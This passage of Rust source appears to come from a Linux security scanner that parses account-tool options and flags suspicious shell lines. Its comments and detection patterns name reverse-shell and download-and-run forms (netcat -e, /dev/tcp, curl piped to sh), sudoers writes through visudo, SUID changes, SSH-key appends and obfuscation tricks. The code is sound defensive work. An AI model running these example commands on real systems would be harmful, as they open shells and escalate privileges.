    "bcdefgGkKpRPsuZ",
    &[
        ("badname", false),
        ("base-dir", true),
        ("btrfs-subvolume-home", false),
        ("comment", true),
        ("home-dir", true),
        ("defaults", false),
        ("expiredate", true),
        ("inactive", true),
        ("add-subids-for-system", false),
        ("gid", true),
        ("groups", true),
        ("help", false),
        ("skel", true),
        ("key", true),
        ("no-log-init", false),
        ("create-home", false),
        ("no-create-home", false),
        ("no-user-group", false),
        ("non-unique", false),
        ("password", true),
        ("system", false),
        ("root", true),
        ("prefix", true),
        ("shell", true),
        ("uid", true),
        ("user-group", false),
        ("selinux-user", true),
        ("selinux-range", true),
    ],
);

/// usermod's options, from `usermod --help` of Debian 13.
const USERMOD_OPTIONS: (&str, &[(&str, bool)]) = (
    "cdefgGlpPRsuvVwWZ",
    &[
        ("append", false),
        ("badname", false),
        ("comment", true),
        ("home", true),
        ("expiredate", true),
        ("inactive", true),
        ("gid", true),
        ("groups", true),
        ("help", false),
        ("login", true),
        ("lock", false),
        ("move-home", false),
        ("non-unique", false),
        ("password", true),
        ("prefix", true),
        ("remove", false),
        ("root", true),
        ("shell", true),
        ("uid", true),
        ("unlock", false),
        ("add-subuids", true),
        ("del-subuids", true),
        ("add-subgids", true),
        ("del-subgids", true),
        ("selinux-user", true),
        ("selinux-range", true),
    ],
);

/// The options of either program that take a value, for the other account programs.
const SHARED_ACCOUNT_OPTIONS: (&str, &[(&str, bool)]) = (
    "bcdefgGkKlpPRsuZvVwW",
    &[
        ("base-dir", true),
        ("comment", true),
        ("home-dir", true),
        ("home", true),
        ("expiredate", true),
        ("inactive", true),
        ("gid", true),
        ("groups", true),
        ("skel", true),
        ("key", true),
        ("login", true),
        ("password", true),
        ("root", true),
        ("prefix", true),
        ("shell", true),
        ("uid", true),
        ("selinux-user", true),
        ("add-subuids", true),
        ("del-subuids", true),
        ("add-subgids", true),
        ("del-subgids", true),
        ("selinux-range", true),
    ],
);

/// The options of `useradd` or `usermod` as getopt reads them: short ones together (`-ou 0`,
/// `-mou0`, `-aGsudo`), the value of one that takes it in the rest of the word or in the next
/// word, so that the letters of a value (`-c "-o"`) are no options; long ones as `--name=value` or
/// `--name value`, shortened as long as they fit one option (`--ui 0`). Each program has its own
/// options (`-l` takes a value in usermod only, `-b` in useradd only), taken from `--help` of
/// Debian 13's shadow (and useradd's `-l`, which its manual names); other programs (`adduser`)
/// keep the shared list. Each is (the letter or the whole long name, its value).
fn account_options(program: &str, args: &[String]) -> Vec<(String, Option<String>)> {
    let (valued, longs) = match program {
        "useradd" => USERADD_OPTIONS,
        "usermod" => USERMOD_OPTIONS,
        _ => SHARED_ACCOUNT_OPTIONS,
    };
    let shortened = program == "useradd" || program == "usermod";
    // a long option by its whole name or, for useradd and usermod, by the start of only one
    let long_option = |name: &str| -> Option<(&'static str, bool)> {
        if let Some(&(whole, takes)) = longs.iter().find(|(whole, _)| *whole == name) {
            return Some((whole, takes));
        }
        let mut fitting = longs.iter().filter(|(whole, _)| shortened && !name.is_empty() && whole.starts_with(name));
        match (fitting.next(), fitting.next()) {
            (Some(&(whole, takes)), None) => Some((whole, takes)),
            _ => None,
        }
    };
    let mut out = Vec::new();
    let mut words = args.iter();
    while let Some(a) = words.next() {
        if a == "--" {
            break;
        }
        if let Some(long) = a.strip_prefix("--") {
            let (name, value) = match long.split_once('=') {
                Some((name, value)) => (name, Some(value.to_string())),
                None => (long, None),
            };
            match (long_option(name), value) {
                (Some((whole, _)), Some(value)) => out.push((whole.to_string(), Some(value))),
                (Some((whole, true)), None) => out.push((whole.to_string(), words.next().cloned())),
                (Some((whole, false)), None) => out.push((whole.to_string(), None)),
                (None, value) => out.push((name.to_string(), value)),
            }
            continue;
        }
        let Some(cluster) = a.strip_prefix('-').filter(|c| !c.is_empty()) else { continue };
        for (at, c) in cluster.char_indices() {
            if valued.contains(c) {
                let rest = &cluster[at + c.len_utf8()..];
                let value = if rest.is_empty() { words.next().cloned() } else { Some(rest.to_string()) };
                out.push((c.to_string(), value));
                break;
            }
            out.push((c.to_string(), None));
        }
    }
    out
}

/// The files a line writes: the word after `>` or `>>`, the files of `tee`, the last word of `cp`,
/// `mv`, `install` and `ln` or the folder of their `-t`, `of=` of `dd`, the files of `sed -i`, and
/// sudo's rules when `visudo` is given a program that writes as its editor (`EDITOR='tee -a'`).
fn files_written(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut rest = line;
    while let Some(at) = rest.find('>') {
        let after = rest[at + 1..].trim_start_matches('>').trim_start_matches('|');
        // `2>&1` and `>&2` write no file
        if !after.starts_with('&') {
            let word: String =
                after.trim_start().chars().take_while(|c| !c.is_whitespace() && !";|&<>)`".contains(*c)).collect();
            out.push(word.trim_matches(|c| c == '"' || c == '\'').to_string());
        }
        // past the whole `>>`: a run of them is read once
        rest = after;
    }
    for segment in all_segments(line) {
        let Some((program, args)) = program_and_arguments(&segment.words) else { continue };
        let plain = || args.iter().filter(|a| !a.starts_with('-')).cloned();
        match program {
            "tee" => out.extend(plain()),
            "cp" | "mv" | "install" | "ln" | "rsync" | "scp" => {
                out.extend(plain().next_back());
                if program != "rsync" && program != "scp" {
                    out.extend(target_directory(args));
                }
            }
            // the file a download is saved as
            "curl" | "wget" => {
                let long = if program == "curl" { "--output" } else { "--output-document" };
                let target = if program == "curl" { 'o' } else { 'O' };
                // the short options that take a value, in the rest of the word or the next one
                let valued = if program == "curl" { "AbcCdDeEFHKmorTuUwxXyYzPQt" } else { "OoaPtTweiBUQlARDIX" };
                let mut words = args.iter();
                while let Some(a) = words.next() {
                    if a == long {
                        out.extend(words.next().cloned());
                    } else if let Some(file) = a.strip_prefix(&format!("{long}=")) {
                        out.push(file.to_string());
                    } else if let Some(cluster) = a.strip_prefix('-').filter(|c| !c.starts_with('-')) {
                        // options together: `-sSLo FILE`, `-qOFILE`
                        for (at, c) in cluster.char_indices() {
                            if !valued.contains(c) {
                                continue;
                            }
                            let rest = &cluster[at + c.len_utf8()..];
                            let value = if rest.is_empty() { words.next().cloned() } else { Some(rest.to_string()) };
                            if c == target {
                                out.extend(value);
                            }
                            break;
                        }
                    }
                }
            }
            "dd" => out.extend(args.iter().filter_map(|a| a.strip_prefix("of=").map(String::from))),
            "sed" => out.extend(sed_in_place_files(args)),
            "visudo" if writes_through_editor(&segment.words) => {
                out.push(sudoers_file(args));
            }
            _ => {}
        }
    }
    out
}

/// The folder of `-t DIR`, `-tDIR` or `--target-directory=DIR` (`cp`, `mv`, `install`, `ln`).
fn target_directory(args: &[String]) -> Option<String> {
    let mut words = args.iter();
    while let Some(a) = words.next() {
        if a == "--target-directory" {
            return words.next().cloned();
        }
        if let Some(dir) = a.strip_prefix("--target-directory=") {
            return Some(dir.to_string());
        }
        if let Some(cluster) = a.strip_prefix('-').filter(|c| !c.starts_with('-')) {
            // `install -Dt DIR`; the other short options of these programs that take a value
            let Some((at, c)) = cluster.char_indices().find(|(_, c)| "tSgmoZ".contains(*c)) else { continue };
            let rest = &cluster[at + 1..];
            let value = if rest.is_empty() { words.next().cloned() } else { Some(rest.to_string()) };
            if c == 't' {
                return value;
            }
        }
    }
    None
}

/// The files `sed` changes in place (`-i`, `-Ei`, `-ri.bak`, `--in-place`), past its script
/// (the first plain word, unless `-e`, `-f`, `--expression` or `--file` gives it).
fn sed_in_place_files(args: &[String]) -> Vec<String> {
    let (mut in_place, mut script_given, mut plain) = (false, false, Vec::new());
    let mut words = args.iter();
    while let Some(a) = words.next() {
        if a == "--" {
            plain.extend(words.by_ref().cloned());
            break;
        }
        if let Some(long) = a.strip_prefix("--") {
            let name = long.split('=').next().unwrap_or("");
            match name {
                "in-place" => in_place = true,
                "expression" | "file" => {
                    script_given = true;
                    if !long.contains('=') {
                        words.next();
                    }
                }
                "line-length" if !long.contains('=') => {
                    words.next();
                }
                _ => {}
            }
            continue;
        }
        let Some(cluster) = a.strip_prefix('-').filter(|c| !c.is_empty()) else {
            plain.push(a.clone());
            continue;
        };
        for (at, c) in cluster.char_indices() {
            match c {
                // the rest of the word is the suffix of the copy (`-i.bak`, `-ie` is `-i` with `e`)
                'i' => {
                    in_place = true;
                    break;
                }
                'e' | 'f' | 'l' => {
                    script_given |= c != 'l';
                    if cluster[at + 1..].is_empty() {
                        words.next();
                    }
                    break;
                }
                _ => {}
            }
        }
    }
    if !in_place {
        return Vec::new();
    }
    plain.into_iter().skip(usize::from(!script_given)).collect()
}

/// Programs that write a file without asking anyone: as `visudo`'s editor they write sudo's rules.
const WRITING_EDITORS: [&str; 14] =
    ["tee", "sed", "cp", "mv", "dd", "cat", "sh", "bash", "dash", "install", "awk", "perl", "python3", "ed"];

/// Whether `visudo` is given such a program as its editor (`EDITOR='tee -a' visudo`, `env
/// VISUAL=… visudo`, `SUDO_EDITOR=…`).
fn writes_through_editor(words: &[String]) -> bool {
    words.iter().take_while(|w| crate::procinfo::basename(w) != "visudo").any(|w| {
        ["EDITOR=", "VISUAL=", "SUDO_EDITOR="].iter().any(|name| {
            w.strip_prefix(name).is_some_and(|value| {
                let first = value.split_whitespace().next().unwrap_or("");
                WRITING_EDITORS.contains(&crate::procinfo::basename(first))
            })
        })
    })
}

/// The file `visudo` edits: `/etc/sudoers`, or the one of `-f`.
fn sudoers_file(args: &[String]) -> String {
    let mut words = args.iter();
    while let Some(a) = words.next() {
        if a == "-f" || a == "--file" {
            if let Some(file) = words.next() {
                return file.clone();
            }
        } else if let Some(file) = a.strip_prefix("--file=").or_else(|| a.strip_prefix("-f").filter(|f| !f.is_empty()))
        {
            return file.to_string();
        }
    }
    "/etc/sudoers".to_string()
}

/// Programs in temporary folders, also one started from the folder `cd` went to (`cd /tmp && ./x`).
fn temp_folder_issues(cmd: &str, cfg: &Config) -> Vec<(Severity, String)> {
    let mut out = Vec::new();
    let started_here = programs_after_cd(cmd);
    let with_started = if started_here.is_empty() { None } else { Some(format!("{} {cmd}", started_here.join(" "))) };
    let looked_at = with_started.as_deref().unwrap_or(cmd);
    for d in &cfg.temp_dirs {
        let needle = format!("{d}/");
        // desktops keep sockets and settings under /run; only a program started from there counts
        if (d == "/run/user" || d == "/run/lock")
            && !program_words(cmd).iter().chain(&started_here).any(|w| w.starts_with(&needle))
        {
            continue;
        }
        if let Some(pos) = looked_at.find(&needle) {
            let after = &looked_at[pos + needle.len()..];
            let hidden = after.starts_with('.');
            if d.contains("shm") || hidden {
                out.push((Severity::Critical, format!("runs from {d}{}", if hidden { " (hidden file)" } else { "" })));
            } else {
                out.push((Severity::High, format!("points to temporary directory {d}")));
            }
        }
    }
    out
}

/// The script a shell or an interpreter runs from the current folder (`bash x.sh`, `sh ./x.sh`,
/// `python3 -u x.py`): its first word after plain flags, when that is a relative path. An option
/// that gives the code or takes a value (`-c`, `-e`, `-m`, `-o` …) means there is no such script.
fn script_of<'w>(program: &str, args: &'w [String]) -> Option<&'w str> {
    let base = program.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    let runs_scripts = ["sh", "bash", "dash", "zsh", "ksh", "mksh", "python", "perl", "ruby", "node", "php", "lua"];
    if !runs_scripts.contains(&base) {
        return None;
    }
    for arg in args {
        match arg.strip_prefix('-') {
            Some(flags) if !flags.is_empty() && !flags.starts_with('-') => {
                if flags.contains(['c', 'e', 'E', 'm', 'o', 'O', 'r', 'W', 'X', 'I', 's']) {
                    return None;
                }
            }
            Some(_) => return None,
            None => {
                return Some(arg.strip_prefix("./").unwrap_or(arg))
                    .filter(|a| !a.is_empty() && !a.starts_with(['/', '~', '$']) && !a.starts_with("../"));
            }
        }
    }
    None
}

/// The programs a line starts from the folder an earlier `cd` of it went to (`cd /tmp && ./x` starts
/// `/tmp/x`), as full paths.
fn programs_after_cd(line: &str) -> Vec<String> {
    let mut folder: Option<String> = None;
    let mut out = Vec::new();
    for segment in segments(line) {
        let Some((program, args)) = program_and_arguments(&segment.words) else { continue };
        if program == "cd" || program == "pushd" {
            folder = args.iter().find(|a| !a.starts_with('-')).filter(|d| d.starts_with('/')).cloned();
            continue;
        }
        let Some(dir) = &folder else { continue };
        if let Some(name) = segment
            .words
            .iter()
            .find(|w| w.starts_with("./") && crate::procinfo::basename(w) == program)
            .and_then(|w| w.strip_prefix("./"))
            .or_else(|| script_of(program, args))
        {
            out.push(format!("{}/{name}", dir.trim_end_matches('/')));
        }
    }
    out
}

/// Assess a command or script line. An empty list means nothing suspicious. A line longer than
/// [`ANALYZED_LINE`] is analyzed in its first [`ANALYZED_LINE`] bytes, and the rest is noted as not
/// looked at.
pub fn analyze_command(cmd: &str, cfg: &Config) -> Vec<CmdIssue> {
    // the module's time is up: the lines that are left are not analyzed (see `deadline`)
    if crate::deadline::passed() {
        return Vec::new();
    }
    let cmd = if cmd.len() > ANALYZED_LINE {
        let mut end = ANALYZED_LINE;
        while !cmd.is_char_boundary(end) {
            end -= 1;
        }
        crate::cutshort::note_later(format!(
            "Incomplete: a command line of {} bytes was analyzed only in its first {} bytes",
            cmd.len(),
            end
        ));
        &cmd[..end]
    } else {
        cmd
    };
    // `${IFS}` and `$IFS` stand for a blank, so that `curl${IFS}http://x|sh` is read as written out
    let spaced;
    let cmd = if cmd.contains("$IFS") || cmd.contains("${IFS}") {
        spaced = cmd.replace("${IFS}", " ").replace("$IFS", " ");
        spaced.as_str()
    } else {
        cmd
    };
    let mut out = analyze_line(cmd, cfg);
    // a substitution may give nothing at all (`adduser $(true) anna sudo` is `adduser anna sudo`,
    // `n$(true)c` is `nc`): the line is judged that way too, the worse of each kept
    // twice: without the ones inside words alone (`$(true)eval "$(curl x)"` keeps its
    // substitution word), and without all
    let glued = without_bare_substitutions(cmd, false);
    let all = without_bare_substitutions(cmd, true);
    for without in glued.iter().chain(all.iter().filter(|a| Some(*a) != glued.as_ref())) {
        for issue in analyze_line(without, cfg) {
            match out.iter_mut().find(|i| i.reason == issue.reason) {
                Some(i) => i.severity = i.severity.max(issue.severity),
                None => out.push(issue),
            }
        }
    }
    out
}

/// The line with command substitutions taken out (`$(…)`, a backquote, `"$(…)"`): those inside a
/// word or beside an operator alone, and with `whole_words` also those that are a word of their
/// own, with the blank after them; a lookup (`$(command -v nc)`) is the name it looks up. `None`
/// when it takes out nothing. Where each parenthesis closes and where the next backquote
/// stands are found first, so the line is read in time that grows with its length.
fn without_bare_substitutions(cmd: &str, whole_words: bool) -> Option<String> {
    if !cmd.contains("$(") && !cmd.contains('`') {
        return None;
    }
    let chars: Vec<char> = cmd.chars().collect();
    let mut closes: Vec<Option<usize>> = vec![None; chars.len()];
    let mut open = Vec::new();
    for (at, c) in chars.iter().enumerate() {
        match c {
            '(' => open.push(at),
            ')' => {
                if let Some(from) = open.pop() {
                    closes[from] = Some(at);
                }
            }
            _ => {}
        }
    }
    let mut next_tick: Vec<Option<usize>> = vec![None; chars.len() + 1];
    for at in (0..chars.len()).rev() {
        next_tick[at] = if chars[at] == '`' { Some(at) } else { next_tick[at + 1] };
    }
    // how many substitutions start before each place, to know whether one holds another
    let mut starts = vec![0usize; chars.len() + 1];
    for at in 0..chars.len() {
        let opens = chars[at] == '`' || (chars[at] == '$' && chars.get(at + 1) == Some(&'('));
        starts[at + 1] = starts[at] + usize::from(opens);
    }
    // where a substitution that starts at `at` ends (one past it), quoted or not
    let ends = |at: usize| -> Option<usize> {
        let quoted = chars[at] == '"';
        let start = at + usize::from(quoted);
        let end = match chars.get(start)? {
            '`' => next_tick[start + 1]? + 1,
            '$' if chars.get(start + 1) == Some(&'(') => closes[start + 1]? + 1,
            _ => return None,
        };
        if quoted {
            (chars.get(end) == Some(&'"')).then_some(end + 1)
        } else {
            Some(end)
        }
    };
    // what a substitution from `at` to `end` holds, when it holds no other one: one that holds
    // another stays, and the inner ones go (`x=$($(true)python3 …)` is `x=$(python3 …)`)
    let inner = |at: usize, end: usize| -> Option<String> {
        let start = at + usize::from(chars[at] == '"');
        let from = start + if chars[start] == '`' { 1 } else { 2 };
        let to = end - 1 - usize::from(chars[at] == '"');
        (starts[to] == starts[from]).then(|| chars[from..to].iter().collect())
    };
    let mut out = String::with_capacity(cmd.len());
    let mut removed = false;
    let mut at = 0;
    while at < chars.len() {
        let word_start = at == 0 || chars[at - 1].is_whitespace();
        // a whole word (the blank after it goes too), or one inside a word or beside an operator
        // alone (`n$(true)c`, `|$(true) chpasswd`)
        // one after `=` is a value (`x=$(curl …)`) and stays
        let end = ends(at).filter(|_| at == 0 || chars[at - 1] != '=');
        let whole = end.is_some_and(|end| word_start && chars.get(end).is_none_or(|c| c.is_whitespace()));
        if let Some(end) = end.filter(|_| whole && !whole_words) {
            // a word of its own that stays: as written, quotes and all
            out.extend(&chars[at..end]);
            at = end;
            continue;
        }
        let found = end.filter(|_| whole || chars[at] != '"').and_then(|end| inner(at, end).map(|text| (end, text)));
        if let Some((end, text)) = found {
            removed = true;
            let words: Vec<String> = text.split_whitespace().map(String::from).collect();
            match looked_up(&words) {
                // `$(command -v nc)` stays the program it names
                Some(name) => out.push_str(name),
                None if whole => {
                    at = end + 1;
                    continue;
                }
                None => {}
            }
            at = end;
            continue;
        }
        out.push(chars[at]);
        at += 1;
    }
    removed.then_some(out)
}

/// [`analyze_command`] for a line already cut to length.
fn analyze_line(cmd: &str, cfg: &Config) -> Vec<CmdIssue> {
    let mut out = Vec::new();
    let lower = cmd.to_lowercase();
    let mut add = |sev: Severity, reason: &str| {
        if !out.iter().any(|i: &CmdIssue| i.reason == reason) {
            out.push(CmdIssue { severity: sev, reason: reason.to_string() });
        }
    };

    for (severity, reason) in temp_folder_issues(cmd, cfg) {
        add(severity, &reason);
    }
    // a home folder in what runs: a program started from it, or a path that is given as what to
    // run (a setting, a unit). Not when it is only the folder that an ordinary tool is asked to
    // look at or copy (`ls /home/anna`, `tar czf x.tgz /home/anna`).
    const READS_FILES: [&str; 24] = [
        "ls", "cat", "tar", "cp", "mv", "rsync", "du", "find", "grep", "chown", "chmod", "mkdir", "rm", "test", "[",
        "stat", "touch", "ln", "df", "echo", "printf", "cd", "head", "tail",
    ];
    // the line's commands, read once: a substitution's own and the one around it apart
    let segmented = all_segments(cmd);
    let home_runs = segmented.iter().any(|s| {
        s.words.iter().any(|w| w.contains("/home/"))
            && !program_and_arguments(&s.words).is_some_and(|(program, _)| READS_FILES.contains(&program))
    });
    if home_runs {
        add(Severity::High, HOME_REASON);
    }

    // decoding and obfuscation
    let (decodes_base64, decodes_hex) = decodes(&segmented);
    if lower.contains("base64 -d")
        || lower.contains("base64 --decode")
        || lower.contains("b64decode")
        || lower.contains("frombase64")
        || lower.contains("base64 -di")
        || decodes_base64
    {
        add(Severity::Critical, "decodes base64 at run time");
    }
    if decodes_hex {
        add(Severity::High, "decodes hex at run time (xxd -r)");
    }
    let long_blob = cmd.split(|c: char| !is_b64_char(c)).any(|tok| {
        tok.len() >= 60 && tok.chars().any(|c| c.is_ascii_digit()) && tok.chars().any(|c| c.is_ascii_uppercase())
    });
    if long_blob {
        add(Severity::High, "contains a long base64-like string");
    }
    if cmd.matches("\\x").count() >= 8 {
        add(Severity::High, "contains hex-encoded characters (\\x..)");
    }
    // `eval` as a word, or a call of `eval(` or `exec(`: not the end of `medieval` or `codec(`
    if lower.split(|c: char| c.is_whitespace() || "'\";&|`$({}".contains(c)).any(|w| w == "eval")
        || calls(&lower, "eval(")
        || calls(&lower, "exec(")
    {
        add(Severity::Medium, "uses eval/exec");
    }

    // reverse shells and downloads
    if cmd.contains("/dev/tcp/") || cmd.contains("/dev/udp/") {
        add(Severity::Critical, "uses /dev/tcp or /dev/udp (bash networking, typical reverse shell)");
    }
    // quotes, parentheses and substitutions must not hide a command (`sh -c 'curl … | sh'`,
    // `(nc -e /bin/sh x) &`, `nc $(cat /tmp/ip) 443 -e /bin/sh`)
    let has_tool = |names: &[&str]| {
        segmented.iter().any(|s| s.words.iter().any(|w| names.contains(&crate::procinfo::basename(w))))
    };
    let netcat_runs_a_program = segmented.iter().any(|s| netcat_runs_a_program(&s.words));
    if netcat_runs_a_program {
        add(Severity::Critical, "netcat with -e/-c (starts a shell over the network)");
    }
    if has_tool(&["socat"]) && (lower.contains("exec:") || lower.contains("system:") || lower.contains("shell:")) {
        add(Severity::Critical, "socat with exec:/system:/shell: (shell over the network)");
    }
    if lower.contains("mkfifo") || lower.contains("mknod") && lower.contains(" p") {
        add(Severity::High, "creates a named pipe (common in reverse shells)");
    }
    let downloads = has_tool(&["curl", "wget", "fetch", "tftp", "lwp-download"]);
    // a pipe into a shell or an interpreter that runs what comes in; a filter (`| python3 -m json.tool`,
    // `| perl -pe '...'`, `| sh script.sh`) takes it as data
    let pipes_to_shell = pipes_into_code(&segmented);
    if let Some((severity, reason)) = download_issue(cmd, downloads, pipes_to_shell) {
        add(severity, &reason);
    }
    let tunnel = segmented.iter().find_map(|s| tunnel_of(&s.words, cfg)).map(|reason| (Severity::Medium, reason));
    for (severity, reason) in inline_code(cmd, &lower).into_iter().chain(tunnel) {
        add(severity, &reason);
    }
    if lower.contains("chmod +s")
        || lower.contains("chmod u+s")
        || lower.contains("chmod 4755")
        || lower.contains("chmod 4777")
        || lower.contains("chmod 6755")
    {
        add(Severity::High, "sets the SUID bit");
    }
    for (severity, reason) in rights_and_accounts(cmd, &lower) {
        add(severity, &reason);
    }
    if cmd.contains("LD_PRELOAD") {
        add(Severity::High, "sets LD_PRELOAD");
    }
    if lower.contains("/etc/shadow") {
        add(Severity::High, "touches /etc/shadow");
    }
    if lower.contains("authorized_keys") && (lower.contains(">>") || lower.contains("echo")) {
        add(Severity::Critical, "adds SSH keys");
    }
    if lower.contains("iptables -f") || lower.contains("ufw disable") || lower.contains("setenforce 0") {
        add(Severity::High, "disables firewall/protection");
    }
    if lower.contains("history -c") || lower.contains("unset histfile") || lower.contains("histfile=/dev/null") {
        add(Severity::High, "hides shell history");
    }
    for name in &cfg.known_malware_names {
        if lower.contains(name.as_str()) {
            add(Severity::Critical, &format!("mentions known malware '{name}'"));
        }
    }
    if lower.contains("stratum+tcp") || lower.contains("--donate-level") {
        add(Severity::Critical, MINER_REASON);
    }
    out
}

/// Can others write to a file that controls the system?
pub fn writable_by_others(meta: &std::fs::Metadata) -> bool {
    crate::perms::group_or_others_write(meta.mode())
}

pub fn mode_string(mode: u32) -> String {
    crate::perms::octal(mode)
}

/// Small standard base64 decoder (to read the length of SSH keys).
pub fn base64_decode(input: &str) -> Option<Vec<u8>> {
    fn val(c: u8) -> Option<u32> {
        match c {
            b'A'..=b'Z' => Some((c - b'A') as u32),
            b'a'..=b'z' => Some((c - b'a' + 26) as u32),
            b'0'..=b'9' => Some((c - b'0' + 52) as u32),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    }
    let clean: Vec<u8> = input.bytes().filter(|b| *b != b'=' && !b.is_ascii_whitespace()).collect();
    let mut out = Vec::with_capacity(clean.len() * 3 / 4);
    let mut buf = 0u32;
    let mut bits = 0u32;
    for c in clean {
        buf = (buf << 6) | val(c)?;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(((buf >> bits) & 0xff) as u8);
        }
    }
    Some(out)
}

/// Split a line into words, respecting quotes ("a b" is one word), as [`shell_words`] reads them.
pub fn split_quoted(line: &str) -> Vec<String> {
    shell_words(line, false).into_iter().flat_map(|segment| segment.words).collect()
}

/// The time of a log line: ISO ("2026-11-25T10:00:00+01:00", journal or rsyslog) or the old syslog
/// format "Nov 25 10:00:00", whose year is taken from `reference` (the previous year when that
/// would put the line in the future).
pub fn log_line_time(line: &str, reference: DateTime) -> Option<DateTime> {
    let mut words = line.split_whitespace();
    let first = words.next()?;
    if first.starts_with(|c: char| c.is_ascii_digit()) {
        return clock::parse_iso(first).map(|(_, wall)| wall);
    }
    let stamp = format!("{first} {} {}", words.next()?, words.next()?);
    let with_year = |year: i16| DateTime::strptime("%Y %b %d %H:%M:%S", format!("{year} {stamp}")).ok();
    match with_year(reference.year()) {
        Some(t) if t.duration_since(reference) <= SignedDuration::from_hours(24) => Some(t),
        _ => with_year(reference.year() - 1),
    }
}

/// Keep only the log lines of the last `days` days. On the running system, "now" is the end of that
/// window; for a mounted disk or test folder, it is the newest line in the log. Lines without a
/// readable time are kept.
pub fn recent_lines(lines: Vec<&str>, days: u32, live: bool) -> Vec<&str> {
    let now = clock::wall(clock::now());
    let reference = if live { now } else { lines.iter().filter_map(|l| log_line_time(l, now)).max().unwrap_or(now) };
    // more days than the calendar supports: keep everything
    let oldest =
        reference.checked_sub(SignedDuration::from_hours(24 * i64::from(days.max(1)))).unwrap_or(DateTime::MIN);
    lines.into_iter().filter(|l| log_line_time(l, reference).map(|t| t >= oldest).unwrap_or(true)).collect()
}

/// The shell startup files of the system: what every login, shell or zsh session reads. One list
/// for the analysis of their lines, the environment they set and what starts on its own.
pub const SYSTEM_SHELL_FILES: [&str; 9] = [
    "/etc/profile",
    "/etc/bash.bashrc",
    "/etc/zsh/zshrc",
    "/etc/zsh/zprofile",
    "/etc/zsh/zshenv",
    "/etc/zsh/zlogin",
    "/etc/zsh/zlogout",
    "/etc/fish/config.fish",
    "/etc/environment",
];

/// The shell startup files in a home folder (relative to it): bash's (Debian's `.bashrc` also reads
/// `.bash_aliases`), zsh's and fish's.
pub const HOME_SHELL_FILES: [&str; 12] = [
    ".bashrc",
    ".bash_aliases",
    ".profile",
    ".bash_profile",
    ".bash_login",
    ".bash_logout",
    ".zshrc",
    ".zprofile",
    ".zshenv",
    ".zlogin",
    ".zlogout",
    ".config/fish/config.fish",
];

/// Is `file` a shell startup file of a home folder (see [`HOME_SHELL_FILES`])?
pub fn is_home_shell_file(file: &str) -> bool {
    HOME_SHELL_FILES.iter().any(|f| file.strip_suffix(f).is_some_and(|before| before.ends_with('/')))
}
